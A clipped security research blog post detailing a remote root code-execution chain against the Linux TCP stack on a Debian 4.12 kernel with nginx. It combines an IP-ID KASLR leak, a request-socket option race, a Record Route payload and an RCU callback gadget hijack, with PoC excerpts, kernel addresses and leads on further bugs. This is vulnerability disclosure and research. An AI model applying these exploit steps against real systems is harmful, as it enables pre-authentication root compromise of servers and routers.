---
title: "THE TCP RCE: The Remote Write Missing from the Patch Notes"
source: https://v4bel.github.io/linux/2026/12/24/the-tcp-rce.html
source_host: v4bel.github.io
clip_date: 2026-12-29T10:26:37+08:00
trace_id: 11bd36ec-0703-4e83-87db-ac1bfd4468e6
content_hash: 39818962d3c61ec6bcf06c16b0f55fc83341f709a7ab76656cb2e089b7da3abd
status: synced
tags: []
series: null
feed_source: v4bel·Linux内核漏洞
ai_summary: null
ai_summary_style: null
images_status:
  total: 1
  succeeded: 1
  failed_urls: []
notion_page_id: 44575244-d011-8168-8491-f1b4225c8cb1
ioc:
  cves:
    - CVE-2019-10639
    - CVE-2026-99288
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

[All writing](https://v4bel.github.io/) On this page

![demo](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c361a3122162c418.gif)

## Introduction

My earlier work, [NoisyTCP (CVE-2026-99288)](https://github.com/V4bel/NoisyTCP), exposed an unstable remote use-after-free path. I began a follow-up study to turn that path into a general-purpose TCP RCE. That work produced several interesting byproducts, including concrete techniques for achieving RCE using only TCP packets. As I continued tracing the TCP code with `git blame`, I found patches for bugs that could be exploited for RCE using some of those techniques. This article grew out of those findings.

TCP RCE is a fascinating research topic. Whether the target is a web server or a router, a plain TCP listener is enough for **pre-auth** command execution as **root** on the target, without fiddly requirements such as netfilter or special sockets. As far as the public record shows, this is the first work to demonstrate RCE against a plain TCP listener with KASLR enabled and release a public PoC. I will walk through the complete chain using the public PoC and demo.

The NoisyTCP follow-up also turned up several other bizarre findings. I plan to publish them in a series of posts, and I hope those posts lead to more research in this area.

The PoC code and usage instructions are in the [THE-TCP-RCE repository](https://github.com/V4bel/THE-TCP-RCE).

## Beyond the Patch Messages

Patch commit messages usually describe the observed symptom and why the change was made. In particular, when a patch addresses a bug that syzbot reproduced through a local path, its author has no reason to analyze remote input paths separately. It is natural for a commit message to omit remote triggering or RCE potential, and many such bugs have no CVE. Finding patches for remotely triggerable bugs therefore requires tracing the change history with `git blame` and manually auditing the code before and after each fix, rather than merely reading commit messages. A patch can also hide a variant triggered by remote packets whose behavior differs markedly from the symptom described in its message.

For example, the message for `729235554d80` only says which socket reference must be released when TCP-MD5 validation fails.

```
texttcp: md5: release request socket instead of listener

If tcp_v4_inbound_md5_hash() returns an error, we must release
the refcount on the request socket, not on the listener.

Fixes: 079096f103fac ("tcp/dccp: install syn_recv requests into ehash table")
```

Yet an ACK carrying an MD5 option can reach this error path even when the plain TCP listener has no MD5 key configured. The listener reference count is decremented incorrectly, causing the listener to be freed early. A subsequent packet then causes a use-after-free write. The commit message alone does not reveal this remote UAF path.

## Bug 1: TCP request-socket IPv4 option ownership race (c92e8c02fe66)

The IPv4 Record Route option on a SYN is stored separately in the request socket’s `ireq->opt`. It is not a TCP option. First, consider `tcp_v4_save_options()` and `tcp_v4_init_req()`.

```rust
static inline struct ip_options_rcu *tcp_v4_save_options(struct sk_buff *skb)
{
	const struct ip_options *opt = &TCP_SKB_CB(skb)->header.h4.opt;
	struct ip_options_rcu *dopt = NULL;

	if (opt->optlen) {
		int opt_size = sizeof(*dopt) + opt->optlen;

		dopt = kmalloc(opt_size, GFP_ATOMIC); // <=[1]
		if (dopt && __ip_options_echo(&dopt->opt, skb, opt)) {
			kfree(dopt);
			dopt = NULL;
		}
	}
	return dopt;
}

static void tcp_v4_init_req(struct request_sock *req,
				    const struct sock *sk_listener,
				    struct sk_buff *skb)
{
	struct inet_request_sock *ireq = inet_rsk(req);

	sk_rcv_saddr_set(req_to_sk(req), ip_hdr(skb)->daddr);
	sk_daddr_set(req_to_sk(req), ip_hdr(skb)->saddr);
	ireq->opt = tcp_v4_save_options(skb); // <=[2]
}
```

\[1\] allocates the object that holds the IPv4 option. \[2\] stores its pointer in the request socket. When the final ACK arrives, `tcp_check_req()` creates a child socket. The following `tcp_v4_syn_recv_sock()` passes the option to that child before ownership of the request is resolved.

```rust
struct sock *tcp_v4_syn_recv_sock(const struct sock *sk, struct sk_buff *skb,
				  struct request_sock *req,
				  struct dst_entry *dst,
				  struct request_sock *req_unhash,
				  bool *own_req)
{
	[...]
	newsk = tcp_create_openreq_child(sk, req, skb);
	[...]
	inet_opt	      = ireq->opt;
	rcu_assign_pointer(newinet->inet_opt, inet_opt);
	ireq->opt	      = NULL; // <=[3]
	[...]
	*own_req = inet_ehash_nolisten(newsk, req_to_sk(req_unhash)); // <=[4]
	if (*own_req)
		tcp_move_syn(newtp, req);

	return newsk;
	[...]
}
```

If two CPUs process the same request and both read `ireq->opt` before the NULL store at \[3\], the two children receive the same option-object address in their `inet_opt` fields. At the ehash insertion at \[4\], only one child wins ownership of the request. The losing child’s `inet_sock_destruct()` calls `kfree()` on the option object, but the winning child’s `inet_opt` still holds its freed address. The losing child’s references are released along the following two paths. The `sock_put()` calls occur at different sites.

```
tcp_v4_rcv()
  tcp_check_req()
    tcp_v4_syn_recv_sock()
      inet_ehash_nolisten()
        inet_ehash_insert()
        inet_csk_destroy_sock()
          sock_put()

tcp_v4_rcv()
  tcp_check_req()
    inet_csk_complete_hashdance()
      sock_put()
        sk_free()
          __sk_free()
            sk_destruct()
              __sk_destruct()
                inet_sock_destruct()
                  kfree(inet->inet_opt)
```

When the winning child sends a TCP packet, the path reaches `ip_queue_xmit()` through `tcp_transmit_skb()`. `ip_queue_xmit()` reads the winner’s `inet_opt` and uses its `optlen` when constructing the IPv4 header.

```rust
int ip_queue_xmit(struct sock *sk, struct sk_buff *skb, struct flowi *fl)
{
	struct inet_sock *inet = inet_sk(sk);
	[...]
	struct ip_options_rcu *inet_opt;
	[...]
	rcu_read_lock();
	inet_opt = rcu_dereference(inet->inet_opt);
	[...]
	skb_push(skb, sizeof(struct iphdr) + (inet_opt ? inet_opt->opt.optlen : 0));
	[...]
}
```

This can produce a use-after-free read of `optlen` from the freed option object. `rcu_read_lock()` does not delay the immediate `kfree()` on the losing path.

The PoC uses a second free when the winning connection closes. After the loser frees the option object, a later socket’s `socket_wq` can occupy the same slab slot and be queued for RCU freeing. The winner’s `inet_sock_destruct()` then calls `kfree()` again through its stale `inet_opt` pointer, freeing that `socket_wq` early. If the option storage for a response carrying a 40-byte IPv4 Record Route option subsequently reuses the same slot, the scheduled RCU callback uses the overwritten function pointer.

## Bug 2: TCP out-of-order queue stale-tail use-after-free (76f0dcbb5ae1a7)

This bug was fixed in an -rc release and is not part of the public PoC chain. I include it to show another path: a remote write alters a socket security hook, a later request invokes `orderly_poweroff()`, and a kworker processes the queued work and executes a command through `run_cmd()`. The analysis uses Linux development-tree commit `bf0a6dae9d2741`, immediately before the fix. An out-of-order segment A arrives first and becomes the queue’s last `skb`. A longer segment B with the same starting sequence replaces A, freeing A. In this vulnerable tree, `ooo_last_skb` still points to A, so the next segment accesses that freed object.

The following part of `tcp_data_queue_ofo()` records the last `skb`, then replaces and frees the previous entry.

```rust
static void tcp_data_queue_ofo(struct sock *sk, struct sk_buff *skb)
{
	[...]
	if (RB_EMPTY_ROOT(&tp->out_of_order_queue)) {
		[...]
		tp->ooo_last_skb = skb; // <=[5]
		goto end;
	}
	[...]
	if (!before(seq, TCP_SKB_CB(tp->ooo_last_skb)->end_seq)) {
		parent = &tp->ooo_last_skb->rbnode; // <=[6]
		p = &parent->rb_right;
		goto insert;
	}
	[...]
				rb_replace_node(&skb1->rbnode, &skb->rbnode,
						&tp->out_of_order_queue); // <=[7]
				[...]
				__kfree_skb(skb1); // <=[8]
	[...]
}
```

At \[5\], the code caches a pointer to the last `skb` for the fast path, and \[6\] reuses that pointer. \[7\] replaces A with B, then \[8\] frees A. In the vulnerable tree, `ooo_last_skb` still points to A after this path, and the next segment reaches freed A through \[6\].

If A’s freed slot is reclaimed by a long pathname component from a GET request handled by nginx, bytes of that name can serve as forged `sk_buff` fields. The relevant copy path in `skb_try_coalesce()` is shown below.

```go
bool skb_try_coalesce(struct sk_buff *to, struct sk_buff *from,
			      bool *fragstolen, int *delta_truesize)
{
	[...]
	if (len <= skb_tailroom(to)) {
		if (len)
			BUG_ON(skb_copy_bits(from, 0, skb_put(to, len), len)); // <=[9]
		[...]
	}
	[...]
	to->data_len += len; // <=[10]
	[...]
}
```

If the forged `data_len` is set to the negative of the first coalescing length, the first packet takes the nonlinear branch and \[10\] wraps that value back to zero. The next packet is treated as a linear buffer, so `skb_copy_bits()` at \[9\] copies data to the forged `head+tail` location. The PoC uses a 64-byte write to overwrite `poweroff_cmd` and a 16-byte write to overwrite `security_hook_heads.socket_recvmsg`.

When nginx reads an attacker-supplied HTTP GET request from the socket, the security hook invokes `orderly_poweroff()`. A workqueue task later calls `run_cmd()`, which passes the modified command string to a usermode helper for execution.

```cpp
char poweroff_cmd[POWEROFF_CMD_PATH_LEN] = "/sbin/poweroff"; // <=[11]

static int run_cmd(const char *cmd)
{
	char **argv;
	static char *envp[] = {
		"HOME=/",
		"PATH=/sbin:/bin:/usr/sbin:/usr/bin",
		NULL
	};
	int ret;
	argv = argv_split(GFP_KERNEL, cmd, NULL);
	if (argv) {
		ret = call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC); // <=[12]
		argv_free(argv);
	} else {
		ret = -ENOMEM;
	}

	return ret;
}

static int __orderly_poweroff(bool force)
{
	int ret;

	ret = run_cmd(poweroff_cmd); // <=[13]
	[...]
}
```

\[11\] holds the command normally executed. \[13\] passes that string to `run_cmd()`, and `call_usermodehelper()` at \[12\] launches the command with those arguments. The call flow is shown below. The path after `schedule_work()` runs in a separate workqueue task.

```
sock_recvmsg()
  security_socket_recvmsg()
    call_int_hook(socket_recvmsg)
      orderly_poweroff()
        schedule_work(&poweroff_work)

process_one_work()
  poweroff_work_func()
    __orderly_poweroff()
      run_cmd()
        call_usermodehelper()
```

Overwriting `poweroff_cmd` with a chosen command makes the kernel’s usermode helper execute it. I also used a usermode helper as an execution path in my earlier [KVM Escape Trilogy](https://github.com/V4bel/Zapscape) research, inspired by Felix Wilhelm’s [p0 article](https://projectzero.google/2021/06/an-epyc-escape-case-study-of-kvm.html).

## Bug 3: IPv4 IP-ID KASLR side channel (CVE-2019-10639)

This information leak was previously analyzed in the 2019 USENIX Security paper [*From IP ID to Device ID and KASLR Bypass*](https://www.usenix.org/conference/usenixsecurity19/presentation/klein). When the target kernel generates an IPv4 ID, it mixes part of the network namespace object’s address into the hash input. The relevant code in `net_hash_mix()`, `ip_idents_reserve()`, and `__ip_select_ident()` follows.

```cpp
static inline u32 net_hash_mix(const struct net *net)
{
#ifdef CONFIG_NET_NS
	[...]
	return (u32)(((unsigned long)net) >> L1_CACHE_SHIFT); // <=[14]
#else
	return 0;
#endif
}

#define IP_IDENTS_SZ 2048u

u32 ip_idents_reserve(u32 hash, int segs)
{
	u32 *p_tstamp = ip_tstamps + hash % IP_IDENTS_SZ;
	atomic_t *p_id = ip_idents + hash % IP_IDENTS_SZ; // <=[15]
	[...]
	return new - segs;
}

void __ip_select_ident(struct net *net, struct iphdr *iph, int segs)
{
	static u32 ip_idents_hashrnd __read_mostly;
	u32 hash, id;

	net_get_random_once(&ip_idents_hashrnd, sizeof(ip_idents_hashrnd));

	hash = jhash_3words((__force u32)iph->daddr,
			    (__force u32)iph->saddr,
			    iph->protocol ^ net_hash_mix(net),
			    ip_idents_hashrnd); // <=[16]
	id = ip_idents_reserve(hash, segs);
	iph->id = htons(id);
}
```

\[14\] returns part of the `init_net` address when the target has `CONFIG_NET_NS=y`. \[16\] mixes this value with the packet addresses, protocol, and a hash secret generated once and then retained. `ip_idents_reserve()` at \[15\] uses the resulting hash to choose one of 2,048 counters. Repeatedly checking whether replies to different destinations share a counter allows the hash value and KASLR slide to be recovered from the collision pattern.

The PoC applies the paper’s IP-ID technique to ICMP replies generated by IPv4 fragment-reassembly timeouts on the target. It sends only the first IPv4 fragment from addresses in an owned `/24` and withholds the remaining fragments. When the reassembly timer expires, `ip_expire()` sends an ICMP error. The PoC collects the IP-ID from the outer IPv4 header of each reply.

```cpp
static void ip_expire(unsigned long arg)
{
	[...]
	if (!(qp->q.flags & INET_FRAG_FIRST_IN) || !qp->q.fragments)
		goto out;
	[...]
		icmp_send(clone, ICMP_TIME_EXCEEDED,
				  ICMP_EXC_FRAGTIME, 0); // <=[17]
	[...]
}
```

\[17\] is where the reply is generated. The source-level call flow is:

```
ip_expire()
  icmp_send()
    icmp_push_reply()
      ip_push_pending_frames()
        ip_finish_skb()
          __ip_make_skb()
            ip_select_ident()
              ip_select_ident_segs()
                __ip_select_ident()
                  ip_idents_reserve()
```

To trigger this across the Internet, ICMP replies must be routed back to a `/24` owned by the attacker. The PoC observes two waves 450 seconds apart before computing hash candidates, so this stage takes time. It starts the file-creation attempt once the slide has narrowed to a single candidate.

The remote write primitive is the core of this research. The information leak used to bypass KASLR can simply be replaced with another bug.

## Exploit

The PoC in this article first calculates the target kernel’s KASLR slide using Bug 3, then repeatedly triggers the request-socket option ownership race in Bug 1. The demo uses the Debian `4.12.13-1~bpo9+1` kernel and nginx in its default configuration. The target VM has 2 vCPUs and a virtio-net device with 2 RX queues.

Distributing receive IRQs across CPUs can make the race easier to hit, so enabling `irqbalance` may improve the trigger rate. Because `irqbalance` is not commonly used in recent setups, this demo was verified with `irqbalance.service` disabled.

## 1\. Generating ICMP Replies from IPv4 Fragment Reassembly Timeouts

The PoC sends only the first IPv4 fragment to the target’s TCP port 80 from multiple addresses in an IPv4 `/24` that the sender owns. Because the remaining fragments never arrive, the reassembly timer expires and `ip_expire()` sends an ICMP Time Exceeded reply. The relevant part of the sending function, `send_first_fragment()`, is shown below.

```c
ip->id = htons(0x4000 + wave * SAMPLE_COUNT + index);
ip->frag_off = htons(IP_MF); // <=[18]
ip->protocol = IPPROTO_TCP;
ip->saddr = owned_alias_address(config, (unsigned int)index).s_addr;
ip->daddr = config->target.s_addr;
```

The receiving function, `probe_receiver_main()`, identifies each probe using the original fragment ID quoted in the ICMP reply, then reads the IP-ID from the reply’s outer IPv4 header.

```c
int ordinal = ntohs(quoted->id) - 0x4000;
[...]
probe->ids[wave][index] = ntohs(outer->id); // <=[19]
probe->times[wave][index] = monotonic_ns();
```

At \[18\], `IP_MF` indicates that more fragments follow. \[19\] is the measured IP-ID. The ID of the quoted original fragment serves only to identify the reply.

## 2\. Recovering the Slide from IP-ID Collisions

The PoC shuffles 251 addresses 20 times and observes them in two waves. It collects pairs of distinct addresses whose replies arrive within 20 ms in each wave and whose IP-ID difference is +1 or -1 with the same sign in both waves, without reusing an address across pairs. The following `search_slide()` combines the link-time address of `init_net` in the target binary with a slide in 2 MiB increments to reconstruct the hash input.

```cpp
uint32_t mix = (uint32_t)((UINT64_C(0xffffffff81cd6600) +
				   ((uint64_t)slide << 21)) >>
				  6); // <=[20]
uint32_t pmix = 1U ^ mix;
unsigned int train_need = input->count - 2;

for (uint64_t key = 0; key < (UINT64_C(1) << 32); key++) {
	uint32_t secret = (uint32_t)key;
	unsigned int support = 0;

	if (!ipid_pair_matches(input, target_word, input->count - 1,
				       pmix, secret))
		continue; // <=[21]
	[...]
}
```

\[20\] computes the `net_hash_mix(init_net)` value for each slide candidate. \[21\] retains only hash secrets that also satisfy the final independent pair. After testing all 512 slide candidates against the 32-bit secret space, the PoC proceeds only if one candidate remains.

## 3\. Racing Request-Option Ownership with Two Final ACKs

For each attempt, the PoC sends 16 SYNs with a 4-byte Record Route option to create request sockets, then sends the SYN whose request will be raced. After receiving the target’s SYN-ACK, it prepares two ACKs that complete the handshake for the same connection. One is a regular ACK with 40 bytes of TCP NOP options. The other has no TCP options and arrives only after fragment reassembly completes. `run_writer()` sends its first fragment in advance.

```
build_ack_fragments(&frag_ack, (uint16_t)(0xc000U + i),
				    &first_frag, &last_frag);
workers[0].frame = full_ack;
workers[1].frame = last_frag;

send_frame(txfd, &first_frag); // <=[22]
short_sleep_ns(200000L);
atomic_store_explicit(&writer.race_start_ns,
				      monotonic_ns() + 100000ULL,
				      memory_order_release);
atomic_store_explicit(&writer.race_epoch, epoch,
				      memory_order_release);
```

At the scheduled time, one `race_worker_main()` thread sends the full ACK, while the other sends the final fragment of the fragmented ACK.

```
start = atomic_load_explicit(&writer.race_start_ns,
						     memory_order_acquire);
while (monotonic_ns() < start + worker->delay_ns)
	;
send_frame(worker->fd, &worker->frame); // <=[23]
```

\[22\] prepares the reassembly queue first. At \[23\], the PoC sends the full ACK and the final fragment of the fragmented ACK at nearly the same time, aiming for the two child sockets involved in Bug 1 to acquire the same `ireq->opt`. If the losing child frees the option while the winning child retains its pointer, that address can be freed again later. The PoC creates up to 8,000 opportunities for this race.

## 4\. Reusing an RCU Object with Subsequent Sockets and 40-Byte Record Route Options

For each attempt, the PoC sends 32 ACKs carrying IPv4 Record Route (RR) options at their maximum length of 40 bytes. It then creates 16 subsequent TCP connections and holds them open briefly with incomplete HTTP requests. It closes the subsequent connections with RSTs, followed by the original raced connection. The requested allocation sizes are 36 bytes for the earlier request-option object, 64 bytes for the subsequent socket’s `socket_wq`, and 56 bytes for the RR reply-option storage. All three objects go into the `kmalloc-64` cache. Inducing cross-cache reuse remotely is not impossible, but it is a hassle, so the PoC uses objects in the same cache wherever possible.

`sock_alloc_inode()` allocates the wait queue, and `sock_destroy_inode()` schedules its RCU free.

```javascript
static struct inode *sock_alloc_inode(struct super_block *sb)
{
	[...]
	wq = kmalloc(sizeof(*wq), GFP_KERNEL); // <=[24]
	[...]
	RCU_INIT_POINTER(ei->socket.wq, wq);
	[...]
}

static void sock_destroy_inode(struct inode *inode)
{
	[...]
	wq = rcu_dereference_protected(ei->socket.wq, 1);
	kfree_rcu(wq, rcu); // <=[25]
	[...]
}
```

The child socket’s options are freed by `inet_sock_destruct()`.

```
void inet_sock_destruct(struct sock *sk)
{
	[...]
	kfree(rcu_dereference_protected(inet->inet_opt, 1)); // <=[26]
	[...]
}
```

The PoC aims for the `socket_wq` allocated at \[24\] to occupy the option slot freed earlier and for \[25\] to schedule its RCU free. Scheduling the free does not free the object immediately. When the original connection closes, \[26\] must use the winning child’s stale `inet_opt` pointer to free the overlapping slot again before the RCU grace period ends. The 40-byte Record Route reply-option storage carrying the PoC’s file-creation callback payload can then reuse the same slot.

To use 32 of the 40 Record Route bytes as a payload, the kernel must leave the RR address fields untouched. The following excerpts from the PoC’s `build_record_route_ack_frame()` and the kernel’s `ip_options_compile()` show why.

```c
rr[0] = 7;
rr[1] = 40;
rr[2] = 41; // <=[27]
```

```
case IPOPT_RR:
	[...]
	if (optptr[2] <= optlen) { // <=[28]
		[...]
	}
	opt->rr = optptr - iph;
	break;
```

\[27\] sets the RR pointer to 41, beyond the option length of 40. This skips the address-recording branch at \[28\] and preserves the later bytes. When the target responds with an RST to an ACK carrying a 40-byte Record Route option for a nonexistent TCP connection, the original RR is copied into the reply. `ip_setup_cork()` allocates `sizeof(struct ip_options)+40`, or 56 bytes, and copies the entire option into it.

`__ip_options_echo()` copies the received RR into the reply option.

```rust
int __ip_options_echo(struct ip_options *dopt, struct sk_buff *skb,
			      const struct ip_options *sopt)
{
	[...]
	if (sopt->rr) {
		[...]
		memcpy(dptr, sptr+sopt->rr, optlen); // <=[29]
		[...]
	}
	[...]
}
```

`ip_setup_cork()` copies the option into a 56-byte allocation.

```rust
static int ip_setup_cork(struct sock *sk, struct inet_cork *cork,
			 struct ipcm_cookie *ipc, struct rtable **rtp)
{
	[...]
			cork->opt = kmalloc(sizeof(struct ip_options) + 40,
						    sk->sk_allocation); // <=[30]
			[...]
		memcpy(cork->opt, &opt->opt, sizeof(struct ip_options) + opt->opt.optlen);
	[...]
}
```

The PoC places its callback payload in the preserved RR bytes with `set_record_route_creat_payload()`.

```cpp
static void set_record_route_creat_payload(struct frame *out)
{
	[...]
	memcpy(rr + 8, writer.creator_path, sizeof(writer.creator_path)); // <=[31]
	memcpy(rr + 16, writer.creat_word, 8); // <=[32]
	memset(rr + 24, 0, 8); // <=[33]
	memcpy(rr + 32, writer.gadget_word, 8); // <=[34]
	[...]
}
```

At \[29\], `__ip_options_echo()` copies the packet’s 40-byte RR into the reply option. When \[30\] allocates the 56-byte cork storage, the `memcpy()` immediately below it copies the entire option into an object of the same size class.

The source call path is:

```
tcp_v4_rcv()
  tcp_v4_send_reset()
    ip_send_unicast_reply()
      __ip_options_echo()
      ip_append_data()
        ip_setup_cork()
```

Let `W` be the start of `socket_wq` and `H=W+0x28` the start of its embedded `rcu_head`. RR bytes 8 through 39 then correspond to `H-0x10` through `H+0x0f`. \[31\] places `/../pwn\0` at `H-0x10`, and \[32\] places the slide-adjusted `SyS_creat` address at `H-0x08`. \[33\] sets `rcu_head.next` to zero, and \[34\] places the address of a kernel instruction sequence in `rcu_head.func`. This layout works when the frees and reallocations in the preceding steps land in the same slot.

```css
textRR bytes    Offset from H    Overwritten value
[08..15]    H-0x10        "/../pwn\0"                        path
[16..23]    H-0x08        SyS_creat + slide                  call target
[24..31]    H+0x00        0                                  rcu_head.next
[32..39]    H+0x08        platform_pm_resume+0x25+slide     rcu_head.func
```

## 5\. Turning the RCU Callback into a creat Call

Ordinarily, `kfree_rcu(wq, rcu)` encodes a small offset in `rcu_head.func`. When \[34\] replaces this field with an address in kernel text, RCU interprets it as a function pointer.

`__rcu_reclaim()` treats only small offsets as deferred frees.

```cpp
static inline bool __rcu_reclaim(const char *rn, struct rcu_head *head)
{
	unsigned long offset = (unsigned long)head->func;

	[...]
	if (__is_kfree_rcu_offset(offset)) {
		[...]
		kfree((void *)head - offset);
		[...]
	} else {
		[...]
		head->func(head); // <=[35]
		[...]
	}
}
```

`creat()` sets `O_CREAT|O_WRONLY|O_TRUNC`.

```
SYSCALL_DEFINE2(creat, const char __user *, pathname, umode_t, mode)
{
	return sys_open(pathname, O_CREAT | O_WRONLY | O_TRUNC, mode); // <=[36]
}
```

At the call site in \[35\], both `RAX` and the first argument register, `RDI`, point to `H`. `RDX` holds the function address read from `H+8`. In the target binary, `platform_pm_resume+0x25` is at `0xffffffff814acaf5`.

The RCU callback call site and the `platform_pm_resume+0x25` entry point in the target `vmlinux` are shown below.

```yaml
ffffffff810ddba5: mov 0x8(%rax),%rdx
ffffffff810ddba9: cmp $0xfff,%rdx
ffffffff810ddbb0: jbe 0xffffffff810ddcf6
ffffffff810ddbb6: mov %rax,%rdi
ffffffff810ddbb9: call *%rdx

ffffffff814acaf3: jmp *%rax
ffffffff814acaf5: mov -0x8(%rax),%rax
ffffffff814acaf9: sub $0x10,%rdi
ffffffff814acafd: test %rax,%rax
ffffffff814acb00: jne 0xffffffff814acaf3
```

The gadget’s first instruction reads the `SyS_creat` address from `H-0x08`, and its second changes the first argument to the path at `H-0x10`. Execution then reaches the existing `jmp *%rax`. Although the C source at \[36\] calls `sys_open()`, compiler optimization makes `SyS_creat` jump directly to `do_sys_open` in the target binary. The execution path connecting the kernel source to the target binary is:

```
rcu_process_callbacks()
  __rcu_process_callbacks()
    invoke_rcu_callbacks()
      rcu_do_batch()
        __rcu_reclaim()
          head->func(H)
            platform_pm_resume+0x25
              SyS_creat()
                do_sys_open()
                  getname()
                    getname_flags()
                      strncpy_from_user()
                  do_filp_open()
                    path_openat()
                      do_last()
                        lookup_open()
                          dir_inode->i_op->create()
                            ext4_create()
```

If the file does not exist and `O_CREAT` is set, `lookup_open()` calls the directory’s `create` operation directly. On the target’s ext4 filesystem, `ext4_create()` implements that operation.

```
if (!dentry->d_inode && (open_flag & O_CREAT)) {
	[...]
	error = dir_inode->i_op->create(dir_inode, dentry, mode,
							open_flag & O_EXCL); // <=[37]
	[...]
}
```

```
const struct inode_operations ext4_dir_inode_operations = {
	.create		= ext4_create, // <=[38]
	[...]
};
```

\[37\] passes the file-creation request to the directory inode operation. On the target’s ext4 filesystem, \[38\] selects the function called there.

## 6\. The Path Argument and Partial Overwrite by Subsequent Packets

`/../pwn`, including its terminating NUL, fits in an 8-byte slot. The path string resides in kernel slab memory, but `SyS_creat` receives it as a `__user` pointer. When the RCU callback runs, the current task’s `user_addr_max()` must permit that slab address so that `strncpy_from_user()` can read the path and file creation can proceed.

`strncpy_from_user()` checks the address range allowed for the current task.

```cpp
long strncpy_from_user(char *dst, const char __user *src, long count)
{
	[...]
	max_addr = user_addr_max();
	src_addr = (unsigned long)src;
	if (likely(src_addr < max_addr)) { // <=[39]
		[...]
		retval = do_strncpy_from_user(dst, src, count, max);
		[...]
		return retval;
	}
	return -EFAULT;
}
```

After resolving `..`, `follow_dotdot()` calls `follow_mount()` on the resulting path.

```
static int follow_dotdot(struct nameidata *nd)
{
	[...]
	follow_mount(&nd->path); // <=[40]
	[...]
}
```

The address-bound check at \[39\] determines whether the kernel can read the path stored in the slab. At \[40\], after resolving `..` at the root, `follow_dotdot()` traverses the mount covering that location again. The RCU path lookup has a corresponding mount lookup in `follow_dotdot_rcu()`. `/../pwn` can reach the mounted ext4 root without exceeding the 8-byte slot.

The PoC’s `build_tcp_frame()` fills the 4-byte RR option for subsequent requests with the low bytes of a safe return address.

```c
memcpy(ipopt, writer.late_safe_ret_word, 4); // <=[41]
```

On a subsequent request, the `ip_options_rcu` holding a 4-byte Record Route option can take the slot of a `socket_wq` whose callback is pending. Its option data starts at `W+0x20`, or `H-0x08`, so it overwrites only the low four bytes of the previously placed 8-byte `SyS_creat` address. Without accounting for this overwrite, the callback gadget could jump to an invalid address, causing a kernel error and interrupting the file-creation attempt. At \[41\], the PoC selects a value that is also a valid 4-byte Record Route option, so the full address after the partial overwrite becomes `0xffffffff815d0407+slide`. The instructions at this address return to the caller, preventing the callback on the overwritten slot from jumping to an invalid address. \[33\] also keeps `next=0`, preventing the callback list from treating the `SyS_creat` address as the next node. The instructions at this return address in the target `vmlinux` are:

```
ffffffff815d0407: xchg %eax,%edi
ffffffff815d0408: ret $0x0
```

The low two bytes of the address, `07 04`, are the RR type and length. The PoC also checks that the third byte, the pointer, is greater than 4. Execution at this address runs the two instructions above and returns to the RCU call site.

Because the modified RCU callback enters `SyS_creat` through the gadget, the target produces an RCU warning and creates the root-owned `/pwn` file.

## 7\. Switching to Other Commands

To execute a command instead of creating a file, the RCU callback and gadget remain in place, but the call target must change from `SyS_creat` to `run_cmd()`. `run_cmd()` splits the command string into arguments and invokes `call_usermodehelper()` at \[12\] to start the executable. Calling `run_cmd()` directly from an RCU softirq can produce a `scheduling while atomic` warning because it waits in the `UMH_WAIT_EXEC` path.

To pass a longer command than the direct-call approach allows, the RCU callback can enqueue work for a kworker to execute.

```c
/* kmemcg_deactivate_rcufn() */
INIT_WORK(&s->memcg_params.deact_work, kmemcg_deactivate_workfn);
queue_work(memcg_kmem_cache_wq, &s->memcg_params.deact_work); // <=[42]

/* kmemcg_deactivate_workfn() */
s->memcg_params.deact_fn(s); // <=[43]
```

At \[42\], the RCU callback enqueues the work and returns. Later, the kworker calls the function pointer at \[43\], passing `s`. Replacing this pointer with `run_cmd()` and placing the command string in a separate object pointed to by `s` allows a longer command. After `deact_fn(s)` returns, the same work function still accesses cleanup data in `css_put()`, so the command and cleanup data must occupy the appropriate slab slots. Coordinating these additional objects may reduce the success rate compared with the direct-call approach.

## Other Remotely Triggered Bugs

After completing the exploit, I looked further and found several more bugs that can be triggered remotely, although their patch messages did not mention that path. I verified remote triggering, but not RCE. I’ll leave some of these leads for other researchers interested in the area to pursue.

## TCP-MD5 listener use-after-free (729235554d80)

When an ACK carrying an MD5 option reaches a listener with no MD5 key, the vulnerable kernel decrements the listener’s reference count instead of the request socket’s.

```rust
if (sk->sk_state == TCP_NEW_SYN_RECV) {
	struct request_sock *req = inet_reqsk(sk);
	struct sock *nsk = NULL;

	sk = req->rsk_listener; // <=[44]
	if (tcp_v4_inbound_md5_hash(sk, skb))
		goto discard_and_relse;
	if (likely(sk->sk_state == TCP_LISTEN)) {
		nsk = tcp_check_req(sk, skb, req, false);
	} else {
		[...]
	}
	[...]
	if (nsk == sk) {
		sock_hold(sk); // <=[45]
		reqsk_put(req);
	}
	[...]
}
[...]
discard_and_relse:
	sock_put(sk);
	goto discard_it;
```

From \[44\] onward, `sk` points to the listener. When the MD5 check fails, `sock_put(sk)` incorrectly decrements the listener’s reference count, and repeated ACKs free it prematurely. If an invalid ACK for another request makes `tcp_check_req()` return the listener, \[45\] writes four bytes to the freed listener’s reference counter through `sock_hold()`.

## TCP request-timer IPv4 option use-after-free (e8c526f2bdf18)

On a connection with IPv4 options, SYN-ACK retransmission can race with the final ACK. The timer can retain an option pointer while ownership of that option passes to the child socket.

```rust
static bool reqsk_queue_unlink(struct request_sock *req)
{
	struct inet_hashinfo *hashinfo = req_to_sk(req)->sk_prot->h.hashinfo;
	bool found = false;

	if (sk_hashed(req_to_sk(req))) {
		spinlock_t *lock = inet_ehash_lockp(hashinfo, req->rsk_hash);

		spin_lock(lock);
		found = __sk_nulls_del_node_init_rcu(req_to_sk(req));
		spin_unlock(lock);
	}
	if (timer_pending(&req->rsk_timer) && del_timer_sync(&req->rsk_timer)) // <=[46]
		reqsk_put(req);
	return found;
}
```

At \[46\], `timer_pending()` can return false even when the timer callback is already running. The code then skips `del_timer_sync()`, allowing the timer to keep running after the child socket closes and frees the IPv4 options. During retransmission, `ip_build_and_send_pkt()` and `ip_options_build()` read the freed options, causing a use-after-free.

## IPv4 CIPSO option out-of-bounds read (9f3616991233)

When a SYN carrying a CIPSO option reaches Smack’s connection-request check, NetLabel removes the CIPSO option from the request socket. `cipso_v4_delopt()` rescans the remaining IPv4 options but does not stop at the EOL (end-of-options-list) marker.

```python
		while (iter < opt->opt.optlen)
			if (opt->opt.__data[iter] != IPOPT_NOP) {
				iter += opt->opt.__data[iter + 1]; // <=[47]
				optlen_new = iter;
			} else
				iter++;
		hdr_delta = opt->opt.optlen;
		opt->opt.optlen = (optlen_new + 3) & ~3;
```

